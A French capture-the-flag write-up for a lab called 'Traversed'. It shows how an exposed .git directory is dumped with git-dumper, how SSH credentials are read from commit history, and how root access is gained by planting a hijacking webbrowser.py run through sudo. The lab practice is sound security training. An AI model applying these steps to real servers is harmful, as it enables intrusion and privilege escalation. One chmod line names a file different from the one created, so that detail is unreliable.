# Traversed
Explorez l'historique d'un dépôt et récupérez le fichier perdu.


## Démarche
### Reconnaissance
#### nmap
Le premier réflexe, le scan nmap de base

`nmap <address>`

Nous donne le résultat suivant :

PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https

Noter qu'un accès ssh existe

#### gobuster
Comme il est question de trouver un dépôt git exposé passons par gobuster avec
une wordlist élémentaire

`gobuster dir -u http://<address> -w seclists/Discovery/Web-Content/common.txt`

nous donne le résultat suivant :

.git                 (Status: 301) [Size: 169] [--> http://<address>/.git/]
.git/logs/           (Status: 403) [Size: 153]
.git/index           (Status: 200) [Size: 209]
.git/config          (Status: 200) [Size: 138]
.git/HEAD            (Status: 200) [Size: 23]
.htaccess            (Status: 200) [Size: 17]
index.html           (Status: 200) [Size: 533]

Nous apprenons qu'un dépot git est exposé à la racine du site

**http://<address>/.git/**

### Exploitation
Ici il a fallu faire une recherche pour trouver comment récupérer un dépôt git exposé efficacement.
Ainsi l'outil git-dumper est le candidat facile à prendre en main.

#### git-dumper
git-dumper pour récupérer le dépot git
pour ce faire nous devons passer en argument à la commande git-dumper l'address de la cible et un dossier de destination

`git-dumper http://<address>/.git depot`

Ainsi nous obtenons un dossier git contenant un fichier index.php aini que l'arborescence .git

#### Lecture de l'historique git
il nous faut parcourir le dépôt avec les outils git standard

`git log`
Nous apprend grâce aux commentaires qu'a différent moments les identifiants ont été présent dans le fichier index.php

`git show <hash deuxieme commit>` 
nous permet de voir les identifiants qui étaient dans index.php

***hackerdna:Passwod@1***

#### ssh
N'ayant pas trouver de fichier flag dans l'historique git la piste suivante se trouve via ssh
avec les identifiants découvert

`ssh <id>@<address>`
<pass>

Nous ouvre l'accès au serveur

`ls -la`
pour voir ce qu'il y a dans le dossier courant

test.py appartient à root mais ne contient rien d'intéressant

un petit find /home -name flag-user.txt nous indique la présence du fichier dans le répertoire /home

`cat /home/flag-user.txt`
Affiche le premier flag du labo

#### Escalade de privilège
Il nous manque le flag root, en principe cacher dans le dossier /root mais inaccessible en tant qu'utilisateur

Le fichier test.py va nous servir à accèder à ce dernier
ce dernier contient :
*import webbrowser*

Nous devons créer un fichier dans le même dossier portant le nom *webbrowser.py* afin que l'interpreteur python prenne ce dernbier en import avant d'aller chercher ailleurs

Nous créons le fichier avec la commande suivante
echo 'import os; os.system("cat /root/flag-root.txt > /home/hackerdna/flag-root.txt && chmod 777 /home/hackerdna/root.txt")' > webbrowser.py
Cela permet de lire le flag-root.txt puis de l'écrire dans un nouveau fichier flag-root.txt dans le dossier courant et de donner un accès total à ce dernier

reste à exécuter le fichier test.py
sudo -u root /usr/bin/python3 /home/hackerdna/test.py

`cat flag-root.txt`
Affiche le dernier flag

## Ce que j'ai appris
- L'outil git-dumper qui permet de récupérer un dépôt git exposé

## Points d'attention
- Ne pas exposer de dépot git
- Ne pas mettre de "secrets" dans le code source
- Attention aux script root accessible à tous les utilisateurs
